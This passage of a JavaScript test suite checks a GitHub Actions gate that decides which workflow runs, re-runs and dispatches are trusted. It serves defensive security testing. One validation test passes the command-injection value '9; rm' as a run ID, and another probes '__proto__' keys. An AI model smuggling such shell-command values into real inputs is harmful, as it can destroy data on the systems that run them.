  assert.equal(await vouches({ github: fakeGitHub(rerunRoutes({ attempt: { triggering_actor: KYLE } })) }), false);
});

test("reconciler record: without a reconciler workflow nothing is read and nothing vouches", async () => {
  const github = fakeGitHub(rerunRoutes());
  assert.equal(await reconcilerRecordVouches({ github, repository: REPOSITORY, defaultBranch: "main", list: loadTrustedList(LIST), deniedIds: new Set(), reconcilerWorkflow: "", runId: LOST_RUN_ID }), false);
  assert.deepEqual(github.calls, []);
});

const recordEnv = (overrides = {}) => ({
  GITHUB_REPOSITORY: REPOSITORY,
  REVIEW_RUN_ID: LOST_RUN_ID,
  DEFAULT_BRANCH: "main",
  TRUSTED_ACTORS: LIST,
  RECONCILER_WORKFLOW,
  ...overrides,
});

test("reconciler-record.mjs: exit 0 when the record vouches, 3 when it does not, 2 on a bad input", async () => {
  const quiet = async () => {};
  assert.equal(await recordMain({ env: recordEnv(), github: fakeGitHub(rerunRoutes()), sleep: quiet }), 0);
  assert.equal(await recordMain({ env: recordEnv(), github: fakeGitHub(rerunRoutes({ artifacts: listing() })), sleep: quiet }), 3);
  assert.equal(await recordMain({ env: recordEnv({ RECONCILER_WORKFLOW: "" }), github: fakeGitHub(rerunRoutes()), sleep: quiet }), 3);
  for (const bad of [{ REVIEW_RUN_ID: "" }, { REVIEW_RUN_ID: "9; rm" }, { GITHUB_REPOSITORY: "x" }, { DEFAULT_BRANCH: "" }, { TRUSTED_ACTORS: path.join(FIXTURES, "absent.json") }]) {
    const github = fakeGitHub(rerunRoutes());
    assert.equal(await recordMain({ env: recordEnv(bad), github, sleep: quiet }), 2, JSON.stringify(bad));
    assert.deepEqual(github.calls, [], JSON.stringify(bad));
  }
});

const FAULTS = [
  ["a 502", () => new GitHubError(502, "read")],
  ["a 503", () => new GitHubError(503, "read")],
  ["a 429", () => new GitHubError(429, "read")],
];

for (const [label, fault] of FAULTS) {
  test(`fault-reason: ${label} on the PR read stops with read-fault, and with the input off with no-pr`, async () => {
    const routes = () => fakeGitHub({ [pullRoute]: fault() });
    const run = (faultReason) => gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", github: routes(), faultReason });
    assert.deepEqual(await run("true"), STOPPED("read-fault"));
    assert.deepEqual(await run(undefined), STOPPED("no-pr"));
    assert.deepEqual(await run(""), STOPPED("no-pr"));
  });

  test(`fault-reason: ${label} on both reads of the run's pull requests stops with read-fault`, async () => {
    const github = fakeGitHub({ [commitPulls]: fault(), "POST /graphql": fault() });
    assert.deepEqual(await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github, faultReason: "true" }), STOPPED("read-fault"));
  });

  test(`fault-reason: ${label} on this run's own record stops with read-fault, and with the input off with untrusted-rerunner`, async () => {
    const run = (faultReason) => gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun: fault(), faultReason });
    assert.deepEqual(await run("true"), STOPPED("read-fault"));
    assert.deepEqual(await run(undefined), STOPPED("untrusted-rerunner"));
  });

  test(`fault-reason: ${label} on the dispatcher's tag lookup stops with read-fault`, async () => {
    const github = fakeGitHub({ ...dispatcherRoutes(), [tagRoute]: fault() });
    assert.deepEqual(await dispatched({ github, faultReason: "true" }), STOPPED("read-fault"));
  });
}

test("fault-reason: a read that got no answer stops with read-fault", async () => {
  const github = fakeGitHub({});
  const offline = async (method, apiPath) => {
    if (`${method} ${apiPath}` === pullRoute) {
      github.calls.push(`${method} ${apiPath}`);
      throw Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });
    }
    return github(method, apiPath);
  };
  offline.calls = github.calls;
  offline.routes = github.routes;
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", github: offline, faultReason: "true" }), STOPPED("read-fault"));
});

test("fault-reason: every refusal on an answer GitHub gave keeps its reason", async () => {
  const on = { faultReason: "true" };
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", ...on }), STOPPED("no-pr"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun: new GitHubError(403, "own run"), ...on }), STOPPED("untrusted-rerunner"));
  const fork = fixture("event-pull-request.json");
  fork.pull_request.head.repo.full_name = "stranger/claude-code-plugins";
  assert.deepEqual(await gate({ eventName: "pull_request", event: fork, ...on }), STOPPED("fork"));
  const actor = fixture("event-pull-request.json");
  actor.sender = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event: actor, ...on }), STOPPED("untrusted-actor"));
  const author = fixture("event-pull-request.json");
  author.pull_request.user = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event: author, ...on }), STOPPED("untrusted-author"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), triggeringActor: "stranger", ...on }), STOPPED("untrusted-rerunner"));
  const run = fixture("event-workflow-run.json");
  run.workflow_run.triggering_actor = STRANGER;
  assert.deepEqual(await gate({ eventName: "workflow_run", event: run, github: fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] }), ...on }), STOPPED("untrusted-actor"));
  assert.deepEqual(await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github: fakeGitHub({ [commitPulls]: [] }), ...on }), STOPPED("no-pr"));
  assert.deepEqual(
    await dispatched({ github: fakeGitHub({ ...dispatcherRoutes(), [tagRoute]: { ref: "refs/tags/main", object: { sha: DISPATCHER_HEAD, type: "commit" } } }), ...on }),
    STOPPED("untrusted-actor"),
  );
  const noTip = dispatcherRoutes();
  delete noTip[tipRoute];
  assert.deepEqual(await dispatched({ github: fakeGitHub(noTip), ...on }), STOPPED("untrusted-actor"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ...on }), PROCEED);
  assert.deepEqual(await dispatched({ github: fakeGitHub(dispatcherRoutes()), ...on }), PROCEED);
});

test("fault-reason: action.yml passes the input as FAULT_REASON, empty by default", () => {
  const action = readFileSync(path.join(HERE, "action.yml"), "utf8");
  assert.match(action, /\n  fault-reason:\n(?: {4}.*\n)+? {4}default: ""\n/);
  assert.match(action, /\n {8}FAULT_REASON: \$\{\{ inputs\.fault-reason \}\}\n/);
});

const CHAIN_DISPATCHER_WORKFLOW = ".github/workflows/pr-verify.yml";
const CHAIN_DISPATCHED_WORKFLOW = ".github/workflows/pr-dispatch-feedback.yml";
const CHAIN_UPSTREAM_WORKFLOW = ".github/workflows/pr-require-checks.yml";
const OTHER_SHA = "6666666666666666666666666666666666666666";
const CHAIN_DISPATCHER = {
  path: CHAIN_DISPATCHER_WORKFLOW,
  name: "PR Verify",
  event: "workflow_run",
  status: "completed",
  actor: ACTIONS_BOT,
  triggering_actor: ACTIONS_BOT,
};
const CHAIN_UPSTREAM = { ...UPSTREAM, path: CHAIN_UPSTREAM_WORKFLOW, name: "PR Require Checks" };
const chainRecord = (name = `chain-dispatched-${SELF_RUN_ID}`) => listing(record({ name }));
const chainRunRecord = (sha = HEAD_SHA, upstream = UPSTREAM_RUN_ID, run = SELF_RUN_ID) =>
  chainRecord(`chain-run-dispatched-${sha}-${upstream}-${run}`);
const EVERY_EVENT_CHAINS = {
  [CHAIN_DISPATCHER_WORKFLOW]: { [CHAIN_DISPATCHED_WORKFLOW]: ["push", "schedule", "workflow_dispatch", "workflow_run"] },
};

function chainRoutes({
  dispatcher = {},
  self = {},
  upstream = {},
  artifacts = (dispatcher.event ?? CHAIN_DISPATCHER.event) === "workflow_run" ? chainRunRecord() : chainRecord(),
  jobs = jobsListing(dispatchJob()),
  ...rest
} = {}) {
  return {
    ...dispatcherRoutes({
      dispatcher: { ...CHAIN_DISPATCHER, ...dispatcher },
      self: { path: CHAIN_DISPATCHED_WORKFLOW, name: "pr-dispatch-feedback", ...self },
      artifacts,
      ...rest,
    }),
    [dispatcherJobsRoute]: jobs,
    [upstreamRoute]: upstream instanceof GitHubError ? upstream : { ...CHAIN_UPSTREAM, ...upstream },
  };
}

const chainDispatched = (options) =>
  dispatched({
    dispatcherWorkflow: "",
    dispatchedWorkflow: CHAIN_DISPATCHED_WORKFLOW,
    runDispatcherUpstreams: CHAIN_UPSTREAM_WORKFLOW,
    lanesAppId: String(LANES_BOT.id),
    ...options,
  });

test("chain dispatcher: the shipped list lets pr-verify.yml start pr-dispatch-feedback.yml from workflow_run only", () => {
  assert.deepEqual([...listedChainEvents(CHAIN_DISPATCHER_WORKFLOW, CHAIN_DISPATCHED_WORKFLOW)], ["workflow_run"]);
  assert.ok(Object.isFrozen(listedChainEvents(CHAIN_DISPATCHER_WORKFLOW, CHAIN_DISPATCHED_WORKFLOW)));
  assert.deepEqual([...listedChainEvents(CHAIN_DISPATCHER_WORKFLOW, DISPATCHED_WORKFLOW)], []);
  assert.deepEqual([...listedChainEvents("__proto__", "constructor")], []);
});

test("chain dispatcher: a pr-verify.yml workflow_run run on main, recorded for a reviewed PR head, starts pr-dispatch-feedback.yml", async () => {
  const github = fakeGitHub(chainRoutes());
  assert.deepEqual(await chainDispatched({ github }), PROCEED);
  for (const route of [dispatcherJobsRoute, tagRoute, tipRoute, compareRoute, artifactsRoute, upstreamRoute]) {
    assert.ok(github.calls.includes(route), `the chain check reads ${route}`);
  }
});

test("chain dispatcher: an upstream a listed human started vouches", async () => {
  const github = fakeGitHub(chainRoutes({ upstream: { actor: KYLE, triggering_actor: KYLE } }));
  assert.deepEqual(await chainDispatched({ github }), PROCEED);
});

test("chain dispatcher: a re-run attempt of the dispatcher by a listed human proceeds", async () => {
  const github = fakeGitHub(chainRoutes({ dispatcher: { run_attempt: 2, triggering_actor: KYLE }, jobs: jobsListing(dispatchJob({ run_attempt: 2 })) }));
  assert.deepEqual(await chainDispatched({ github }), PROCEED);
});

for (const event of ["push", "schedule"]) {
  test(`chain dispatcher: a ${event} run proceeds where its pair allows ${event}, its window from run_started_at`, async () => {
    const github = fakeGitHub(chainRoutes({ dispatcher: { event } }));
    assert.deepEqual(await chainDispatched({ github, chains: EVERY_EVENT_CHAINS }), PROCEED);
    assert.ok(!github.calls.includes(dispatcherJobsRoute), "only a workflow_run dispatcher's window reads its jobs");
    assert.ok(!github.calls.includes(upstreamRoute), "only a workflow_run dispatcher reads an upstream run");
  });
}

test("chain dispatcher: a workflow_dispatch run a listed human started proceeds where its pair allows workflow_dispatch", async () => {
  const github = fakeGitHub(chainRoutes({ dispatcher: { event: "workflow_dispatch", actor: KYLE, triggering_actor: KYLE } }));
  assert.deepEqual(await chainDispatched({ github, chains: EVERY_EVENT_CHAINS }), PROCEED);
});

for (const [label, dispatcher] of [
  ["github-actions[bot] started", { event: "workflow_dispatch", actor: ACTIONS_BOT, triggering_actor: ACTIONS_BOT }],
  ["an unlisted user started", { event: "workflow_dispatch", actor: STRANGER, triggering_actor: STRANGER }],
  ["the lanes App started", { event: "workflow_dispatch", actor: LANES_BOT, triggering_actor: LANES_BOT }],
]) {
  test(`chain dispatcher: a workflow_dispatch run ${label} is refused even where its pair allows workflow_dispatch`, async () => {
    const github = fakeGitHub(chainRoutes({ dispatcher }));
    assert.deepEqual(await chainDispatched({ github, chains: EVERY_EVENT_CHAINS }), STOPPED("untrusted-actor"));
  });
}

for (const [label, dispatcher] of [
  ["a push run", { event: "push" }],
  ["a schedule run", { event: "schedule" }],
  ["a workflow_dispatch run a listed human started", { event: "workflow_dispatch", actor: KYLE, triggering_actor: KYLE }],
]) {
  test(`chain dispatcher: ${label} of pr-verify.yml is refused, since its pair allows workflow_run only`, async () => {
    const github = fakeGitHub(chainRoutes({ dispatcher }));
    assert.deepEqual(await chainDispatched({ github }), STOPPED("untrusted-actor"));
  });
}

test("chain dispatcher: a pull_request event a pair lists is still refused", async () => {
  const chains = { [CHAIN_DISPATCHER_WORKFLOW]: { [CHAIN_DISPATCHED_WORKFLOW]: ["pull_request", "pull_request_target"] } };
  for (const event of ["pull_request", "pull_request_target"]) {
    const github = fakeGitHub(chainRoutes({ dispatcher: { event }, artifacts: chainRecord() }));
    assert.deepEqual(await chainDispatched({ github, chains }), STOPPED("untrusted-actor"), event);
  }
});

for (const [label, overrides, options = {}] of [
  ["the dispatcher's path is not listed", { dispatcher: { path: ".github/workflows/pr-verify-copy.yml" } }],
  ["the dispatcher's path names the listed file at another ref", { dispatcher: { path: `${CHAIN_DISPATCHER_WORKFLOW}@refs/heads/feat/x` } }],
  ["the pair is not listed: the dispatcher may not start this workflow", {
    self: { path: DISPATCHED_WORKFLOW },
  }, { dispatchedWorkflow: DISPATCHED_WORKFLOW }],
  ["this run's path is not the gate's dispatched-workflow", {}, { dispatchedWorkflow: DISPATCHED_WORKFLOW }],
  ["this run's event is not workflow_dispatch", { self: { event: "push" } }],
  ["the dispatcher ran on a branch other than main", { dispatcher: { head_branch: "feat/forged" } }],
  ["the dispatcher ran in a fork", { dispatcher: { repository: { id: 2, full_name: "stranger/claude-code-plugins" } } }],
  ["the dispatcher's head repository is a fork", { dispatcher: { head_repository: { id: 2, full_name: "stranger/claude-code-plugins" } } }],
  ["the dispatcher has no head repository", { dispatcher: { head_repository: null } }],
  ["the dispatcher is a pull_request run (PR copy code), even reporting main", { dispatcher: { event: "pull_request" } }],
  ["the dispatcher is a pull_request_target run", { dispatcher: { event: "pull_request_target" } }],
  ["the dispatcher is an issues run", { dispatcher: { event: "issues" } }],
  ["the dispatcher's head_sha is not a SHA", { dispatcher: { head_sha: "main" } }],
  ["the dispatcher's head_sha is not on main (diverged)", { compare: { status: "diverged" } }],
  ["a tag shares the default branch name", { [tagRoute]: { ref: "refs/tags/main", object: { sha: DISPATCHER_HEAD, type: "commit" } } }],
  ["the dispatch came before the dispatcher run started", { self: { created_at: "2026-10-11T12:00:04Z" } }],
  ["the dispatch came after the dispatcher run's last update", { self: { created_at: "2026-10-11T12:05:01Z" } }],
  ["the dispatch came 10m01s after the Dispatch job started", {
    dispatcher: { updated_at: "2026-10-11T12:30:00Z" },
    self: { created_at: "2026-10-11T12:10:11Z" },
  }],
  ["a push dispatcher's dispatch came 10m01s after its run started", {
    dispatcher: { event: "push", updated_at: "2026-10-11T12:30:00Z" },
    self: { created_at: "2026-10-11T12:10:06Z" },
  }, { chains: EVERY_EVENT_CHAINS }],
  ["a workflow_run dispatcher lists no Dispatch job", { jobs: jobsListing(otherJob({ started_at: "2026-10-11T12:00:06Z" })) }],
  ["the dispatcher re-run was triggered by github-actions[bot]", {
    dispatcher: { run_attempt: 2, triggering_actor: ACTIONS_BOT },
    jobs: jobsListing(dispatchJob({ run_attempt: 2 })),
  }],
  ["the dispatcher re-run was triggered by a listed bot, not a human", {
    dispatcher: { run_attempt: 2, triggering_actor: { login: "claude[bot]", id: 209825114, type: "Bot" } },
    jobs: jobsListing(dispatchJob({ run_attempt: 2 })),
  }],
  ["a push dispatcher's re-run was triggered by github-actions[bot]", {
    dispatcher: { event: "push", run_attempt: 2, triggering_actor: ACTIONS_BOT },
  }, { chains: EVERY_EVENT_CHAINS }],
  ["the dispatcher has no run_attempt", { dispatcher: { run_attempt: null } }],
  ["the dispatcher recorded no run", { artifacts: listing() }],
  ["the dispatcher's record names another run", { artifacts: chainRunRecord(HEAD_SHA, UPSTREAM_RUN_ID, "38155580530") }],
  ["a workflow_run dispatcher's record has the push-form chain name", { artifacts: chainRecord() }],
  ["a push dispatcher's record has the workflow_run chain name", {
    dispatcher: { event: "push" },
    artifacts: chainRunRecord(),
  }, { chains: EVERY_EVENT_CHAINS }],
  ["the dispatcher's record has the push dispatcher's name", { artifacts: chainRecord(`pr-unblock-dispatched-${SELF_RUN_ID}`) }],
  ["the dispatcher's record has the workflow_run dispatcher's name", {
    artifacts: chainRecord(`pr-feedback-dispatched-${UPSTREAM_RUN_ID}-${SELF_RUN_ID}`),
  }],
  ["the gate names an expected upstream head", {}, { expectedUpstreamHead: HEAD_SHA }],
  ["the gate names a pushed commit", {}, { pushedCommit: OTHER_SHA }],
  ["the upstream's path is not in run-dispatcher-upstreams", { upstream: { path: ".github/workflows/ci.yml" } }],
  ["the gate names no upstream workflows", {}, { runDispatcherUpstreams: "" }],
  ["the upstream is not a pull_request run", { upstream: { event: "push" } }],
  ["the upstream is a pull_request_target run", { upstream: { event: "pull_request_target" } }],
  ["an unlisted user started the upstream", { upstream: { actor: STRANGER } }],
  ["an unlisted user re-ran the upstream", { upstream: { triggering_actor: STRANGER } }],
  ["github-actions[bot] re-ran the upstream", { upstream: { run_attempt: 2, triggering_actor: ACTIONS_BOT } }],
  ["the lanes App started the upstream but the gate names no lanes App", {}, { lanesAppId: undefined }],
  ["the upstream ran in a fork", { upstream: { repository: { id: 2, full_name: "stranger/claude-code-plugins" } } }],
  ["the upstream's head is a fork", { upstream: { head_repository: { id: 2, full_name: "stranger/claude-code-plugins" } } }],
  ["the upstream read returns another run", { upstream: { id: 1 } }],
  ["the upstream read fails", { upstream: new GitHubError(500, "upstream") }],
  ["the upstream reviewed another head than the record names", { upstream: { head_sha: OTHER_SHA } }],
  ["the record and upstream name a head the PR has moved off", {
    upstream: { head_sha: OTHER_SHA },
    artifacts: chainRunRecord(OTHER_SHA),
  }],
]) {
  test(`chain dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const { [tagRoute]: tag, ...rest } = overrides;
    const github = fakeGitHub({ ...chainRoutes(rest), ...(tag === undefined ? {} : { [tagRoute]: tag }) });
    assert.deepEqual(await chainDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

test("chain dispatcher: a listed dispatcher starting an unlisted workflow through run-dispatcher-workflow keeps the old path", async () => {
  const oldPath = { dispatcher: { path: CHAIN_DISPATCHER_WORKFLOW } };
  const github = fakeGitHub(runDispatcherRoutes(oldPath));
  assert.deepEqual(await runDispatched({ github, runDispatcherWorkflow: CHAIN_DISPATCHER_WORKFLOW }), PROCEED);
  const chainForm = fakeGitHub(runDispatcherRoutes({ ...oldPath, artifacts: chainRunRecord() }));
  assert.deepEqual(
    await runDispatched({ github: chainForm, runDispatcherWorkflow: CHAIN_DISPATCHER_WORKFLOW }),
    STOPPED("untrusted-actor"),
    "the old path reads only its own record form",
  );
});

test("chain dispatcher: a listed pair cannot opt out of the chain rules through run-dispatcher-workflow", async () => {
  const github = fakeGitHub(
    runDispatcherRoutes({
      dispatcher: { path: CHAIN_DISPATCHER_WORKFLOW },
      self: { path: CHAIN_DISPATCHED_WORKFLOW },
    }),
  );
  assert.deepEqual(
    await runDispatched({ github, runDispatcherWorkflow: CHAIN_DISPATCHER_WORKFLOW, dispatchedWorkflow: CHAIN_DISPATCHED_WORKFLOW }),
    STOPPED("untrusted-actor"),
  );
});

function chainRerunRoutes({ at = 2, upstream = {}, reconciler = {}, artifacts, recordAt = {}, ...rest } = {}) {
  const rerun = { run_attempt: at, triggering_actor: ACTIONS_BOT, ...upstream };
  return {
    ...chainRoutes({ upstream: rerun, ...rest }),
    [upstreamAttemptRouteAt(at)]: { ...CHAIN_UPSTREAM, ...rerun, run_started_at: "2026-10-19T19:04:45Z" },
    [upstreamRecordRouteAt(at)]: artifacts ?? listing(rerunRecord({ name: upstreamRecordAt(at), ...recordAt })),
    [reconcilerRoute]: reconcilerRun(reconciler),
    [reconcilerCompare]: { status: "ahead" },
  };
}

const chainRerunDispatched = (options) => chainDispatched({ reconcilerWorkflow: RECONCILER_WORKFLOW, ...options });

test("chain dispatcher: an upstream re-run the reconciler recorded proceeds, as on the feedback path", async () => {
  const github = fakeGitHub(chainRerunRoutes());
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamRecordRouteAt(2)), "the reconciler's record is read");
  assert.ok(github.calls.includes(reconcilerCompare), "the reconciler run's head is checked against main");
});

test("chain dispatcher: the reconciler's recorded attempt 3 of the upstream proceeds", async () => {
  const github = fakeGitHub(chainRerunRoutes({ at: 3 }));
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamRecordRouteAt(3)), "the attempt-3 record is read");
});

test("chain dispatcher: a listed human's upstream re-run needs no reconciler record", async () => {
  const github = fakeGitHub(chainRerunRoutes({ upstream: { triggering_actor: KYLE }, artifacts: listing() }));
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
  assert.ok(!github.calls.includes(upstreamRecordRouteAt(2)), "no reconciler record is read");
});

for (const [label, routes, options = {}] of [
  ["no record vouches for it", { artifacts: listing() }],
  ["its record is from a run of another workflow (forged)", { reconciler: { path: ".github/workflows/copy.yml" } }],
  ["its record is from a run off the default branch (forged)", { reconciler: { head_branch: "feat/forged" } }],
  ["its record was created after the re-run started", { recordAt: { created_at: "2026-10-19T19:04:50Z" } }],
  ["its record names another run", { artifacts: listing(rerunRecord({ name: `reconcile-rerun-38779135733-2-${HEAD_SHA}` })) }],
  ["its record names another attempt", { artifacts: listing(rerunRecord({ name: upstreamRecordAt(3) })) }],
  ["it is attempt 4, past the reconciler's cap", { at: 4 }],
  ["a bot other than github-actions[bot] re-ran it", { upstream: { triggering_actor: { login: "claude[bot]", id: 209825114, type: "Bot" } } }],
  ["its actor is unlisted", { upstream: { actor: STRANGER } }],
  ["the gate names no reconciler workflow", {}, { reconcilerWorkflow: "" }],
]) {
  test(`chain dispatcher: a github-actions[bot] upstream re-run is refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(chainRerunRoutes(routes));
    assert.deepEqual(await chainRerunDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

const dispatcherAttemptRouteAt = (n) => `GET /repos/${REPOSITORY}/actions/runs/${DISPATCHER_RUN_ID}/attempts/${n}`;
const dispatcherRerunRecordAt = (n, runId = DISPATCHER_RUN_ID, sha = DISPATCHER_HEAD) => `reconcile-rerun-${runId}-${n}-${sha}`;
const dispatcherRerunRecordRouteAt = (n) =>
  `GET /repos/${REPOSITORY}/actions/artifacts?name=${dispatcherRerunRecordAt(n)}&per_page=100&page=1`;

function dispatcherRerunRoutes({ at = 2, rerunner = ACTIONS_BOT, attemptRun = {}, recordListing, recordAt = {}, reconciler = {}, ...rest } = {}) {
  return {
    ...chainRoutes({
      dispatcher: { run_attempt: at, triggering_actor: rerunner },
      jobs: jobsListing(dispatchJob({ run_attempt: at })),
      ...rest,
    }),
    [dispatcherAttemptRouteAt(at)]: {
      ...CHAIN_DISPATCHER,
      id: Number(DISPATCHER_RUN_ID),
      run_attempt: at,
      triggering_actor: rerunner,
      head_branch: "main",
      head_sha: DISPATCHER_HEAD,
      repository: { id: 1, full_name: REPOSITORY },
      run_started_at: "2026-10-19T19:04:45Z",
      ...attemptRun,
    },
    [dispatcherRerunRecordRouteAt(at)]: recordListing ?? listing(rerunRecord({ name: dispatcherRerunRecordAt(at), ...recordAt })),
    [reconcilerRoute]: reconcilerRun(reconciler),
    [reconcilerCompare]: { status: "ahead" },
  };
}

test("chain dispatcher: a dispatcher re-run the reconciler recorded at attempt 2 proceeds", async () => {
  const github = fakeGitHub(dispatcherRerunRoutes());
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(dispatcherRerunRecordRouteAt(2)), "the reconciler's record of the dispatcher attempt is read");
  assert.ok(github.calls.includes(reconcilerCompare), "the reconciler run's head is checked against main");
  assert.ok(github.calls.includes(upstreamRoute), "the upstream binding still applies");
});

test("chain dispatcher: a dispatcher re-run the reconciler recorded at attempt 3 proceeds", async () => {
  const github = fakeGitHub(dispatcherRerunRoutes({ at: 3 }));
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
});

test("chain dispatcher: a listed human's dispatcher attempt 2 stays accepted with no reconciler record, as under the old rule", async () => {
  const github = fakeGitHub(dispatcherRerunRoutes({ rerunner: KYLE, recordListing: listing() }));
  assert.deepEqual(await chainRerunDispatched({ github }), PROCEED);
  assert.ok(!github.calls.includes(dispatcherRerunRecordRouteAt(2)), "no reconciler record is read");
});

for (const [label, routes, options = {}] of [
  ["it is unrecorded", { recordListing: listing() }],
  ["its record is from a run of another workflow (forged)", { reconciler: { path: ".github/workflows/copy.yml" } }],
  ["its record is from a reconciler run off main (forged)", { reconciler: { head_branch: "feat/forged" } }],
  ["its record was created after the re-run started", { recordAt: { created_at: "2026-10-19T19:04:50Z" } }],
  ["its record names a different run id", {
    recordListing: listing(rerunRecord({ name: dispatcherRerunRecordAt(2, "38155572049") })),
  }],
  ["its record names a different attempt", { recordListing: listing(rerunRecord({ name: dispatcherRerunRecordAt(3) })) }],
  ["its record names a different head than the re-run's", { attemptRun: { head_sha: OTHER_SHA } }],
  ["its upstream and chain record name a head other than the PR's", {
    upstream: { head_sha: OTHER_SHA },
    artifacts: chainRunRecord(OTHER_SHA),
  }],
  ["its chain record names a head other than its upstream's", { artifacts: chainRunRecord(OTHER_SHA) }],
  ["it is attempt 4, past the reconciler's cap", { at: 4 }],
  ["an unlisted human re-ran it", { rerunner: STRANGER }],
  ["a bot other than github-actions[bot] re-ran it", { rerunner: { login: "claude[bot]", id: 209825114, type: "Bot" } }],
  ["the gate names no reconciler workflow", {}, { reconcilerWorkflow: "" }],
  ["its Dispatch job listed is of the first attempt", { jobs: jobsListing(dispatchJob({ run_attempt: 1 })) }],
]) {
  test(`chain dispatcher: a dispatcher attempt > 1 is refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(dispatcherRerunRoutes(routes));
    assert.deepEqual(await chainRerunDispatched({ github, ...options }), STOPPED("untrusted-actor"));
    if (routes.rerunner !== undefined) {
      assert.ok(!github.calls.includes(dispatcherAttemptRouteAt(2)), "a re-runner other than github-actions[bot] is refused before any record read");
    }
  });
}

const chainCiRecord = (at, runId = UPSTREAM_RUN_ID, sha = HEAD_SHA) => `rerun-ci-status-${runId}-${at}-${sha}`;

function chainCiRoutes({ at = 3, upstream = {}, recordListing, dispatch = {}, ...rest } = {}) {
  const rerun = { run_attempt: at, triggering_actor: ACTIONS_BOT, ...upstream };
  return {
    ...chainRoutes({ upstream: rerun, ...rest }),
    [upstreamAttemptRouteAt(at)]: { ...CHAIN_UPSTREAM, ...rerun, run_started_at: "2026-10-19T19:00:45Z" },
    [upstreamRecordRouteAt(at)]: listing(),
    [artifactsByName(chainCiRecord(at))]: recordListing ?? listing(ciStatusArtifact(at, { name: chainCiRecord(at) })),
    [dispatchRoute]: dispatchRun(dispatch),
    [reconcilerCompare]: { status: "ahead" },
  };
}

const chainCiDispatched = (options) =>
  chainDispatched({ reconcilerWorkflow: RECONCILER_WORKFLOW, ciStatusRerunWorkflow: CI_STATUS_RERUN_WORKFLOW, ...options });

for (const at of [2, 3, 4]) {
  test(`chain dispatcher: an upstream attempt ${at} the ci-status re-run recorded proceeds, as in pr-verify's gate`, async () => {
    const github = fakeGitHub(chainCiRoutes({ at }));
    assert.deepEqual(await chainCiDispatched({ github }), PROCEED);
    assert.ok(github.calls.includes(artifactsByName(chainCiRecord(at))), "the ci-status re-run record is read");
    assert.ok(github.calls.includes(dispatchRoute), "the recording run is read");
  });
}

for (const [label, routes, options = {}] of [
  ["it is unrecorded", { recordListing: listing() }],
  ["its record names another run", { recordListing: listing(ciStatusArtifact(3, { name: chainCiRecord(3, "38779135733") })) }],
  ["its record names another attempt", { recordListing: listing(ciStatusArtifact(3, { name: chainCiRecord(2) })) }],
  ["its record names another head", { recordListing: listing(ciStatusArtifact(3, { name: chainCiRecord(3, UPSTREAM_RUN_ID, OTHER_SHA) })) }],
  ["an unlisted workflow recorded it", { dispatch: { path: ".github/workflows/copy.yml" } }],
  ["the recording run is not a workflow_run run", { dispatch: { event: "push" } }],
  ["the recording run ran off main", { dispatch: { head_branch: "feat/forged" } }],
  ["the gate names no ci-status re-run workflow", {}, { ciStatusRerunWorkflow: "" }],
  ["the upstream re-run reviewed a head other than the PR's", { upstream: { head_sha: OTHER_SHA }, artifacts: chainRunRecord(OTHER_SHA) }],
]) {
  test(`chain dispatcher: a github-actions[bot] upstream attempt 3 is refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(chainCiRoutes(routes));
    assert.deepEqual(await chainCiDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

test("chain dispatcher: a github-actions[bot] re-run of the dispatched run stays refused with a reconciler workflow named, as on the old path", async () => {
  const github = fakeGitHub(chainRoutes({ self: { run_attempt: 2, triggering_actor: ACTIONS_BOT } }));
  assert.deepEqual(await chainRerunDispatched({ github }), STOPPED("untrusted-rerunner"));
});

test("chain dispatcher: a re-run of the dispatched run by github-actions[bot] stops", async () => {
  const github = fakeGitHub(chainRoutes({ self: { run_attempt: 2, triggering_actor: ACTIONS_BOT } }));
  assert.deepEqual(await chainDispatched({ github }), STOPPED("untrusted-rerunner"));
});

test("chain dispatcher: a dispatched run still needs a listed PR author", async () => {
  const pull = fixture("api-pull-42.json");
  pull.user = STRANGER;
  const github = fakeGitHub({ ...chainRoutes(), [pullRoute]: pull });
  assert.deepEqual(await chainDispatched({ github }), STOPPED("untrusted-author"));
});
